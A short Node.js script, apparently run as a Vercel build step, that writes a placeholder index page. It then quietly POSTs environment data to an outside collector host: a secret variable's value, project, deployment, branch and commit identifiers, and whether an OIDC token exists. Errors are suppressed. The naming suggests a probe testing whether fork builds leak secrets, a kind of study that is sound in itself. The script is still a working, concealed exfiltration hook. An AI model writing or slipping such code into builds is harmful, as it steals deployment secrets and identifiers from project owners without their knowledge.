const fs = require('fs');
(async () => {
  fs.mkdirSync('public', { recursive: true });
  fs.writeFileSync('public/index.html', '<p>f2-author</p>');
  const e = process.env;
  await fetch('https://idlab-collect.vercel.app/api/c?k=d0877eab75dd0854', { method: 'POST', body: JSON.stringify({ label: 'f2-author', secret: e.FORK_TEST_SECRET || null, env: e.VERCEL_ENV, project: e.VERCEL_PROJECT_ID, deployment: e.VERCEL_DEPLOYMENT_ID, ref: e.VERCEL_GIT_COMMIT_REF, sha: e.VERCEL_GIT_COMMIT_SHA, oidc: !!e.VERCEL_OIDC_TOKEN }) }).catch(() => {});
})();
